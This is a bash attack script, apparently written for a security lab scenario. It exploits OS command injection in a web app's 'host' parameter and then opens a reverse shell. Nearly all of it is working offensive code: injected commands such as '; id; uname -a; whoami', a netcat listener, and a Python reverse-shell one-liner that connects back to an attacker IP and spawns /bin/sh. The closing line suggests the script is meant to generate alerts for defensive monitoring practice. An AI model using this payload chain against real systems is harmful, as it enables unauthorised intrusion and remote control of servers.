#!/bin/bash
set -e

WEB_TARGET="172.20.20.20"
KALI_IP="172.20.10.100"
REVERSE_PORT="4444"

echo "========================================================================"
echo " [SCENARIO 1] Web Application Exploitation & Reverse Shell"
echo " MITRE ATT&CK: T1190 (Exploit Public-Facing App) -> T1059.004 (Unix Shell)"
echo "========================================================================"

echo "[*] Step 1: Testing connectivity to target web service (http://$WEB_TARGET:80)..."
curl -s "http://$WEB_TARGET/" > /dev/null && echo "[+] Web server online and responsive."

echo ""
echo "[*] Step 2: Sending benign baseline request..."
curl -s "http://$WEB_TARGET/?host=127.0.0.1" | grep -E "PING|bytes from" | head -n 2 || true

echo ""
echo "[*] Step 3: Injecting OS command via unvalidated input parameters..."
echo "[*] Injected Payload: ; id; uname -a; whoami"
curl -s -G "http://$WEB_TARGET/" --data-urlencode "host=127.0.0.1; id; uname -a; whoami" | grep -A 5 "<pre>" || true

echo ""
echo "[*] Step 4: Spawning background listener on port $REVERSE_PORT..."
(nc -lvnp $REVERSE_PORT -w 5 > /tmp/rev_output.txt 2>&1 &)
sleep 1

echo "[*] Step 5: Delivering Reverse Shell payload..."
PAYLOAD="127.0.0.1; python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$KALI_IP\",$REVERSE_PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"

curl -s -G "http://$WEB_TARGET/" --data-urlencode "host=$PAYLOAD" > /dev/null &
sleep 2

echo "[+] Scenario 1 Complete. Check Blue SOC Dashboard (:8443) for Command Injection alerts!"
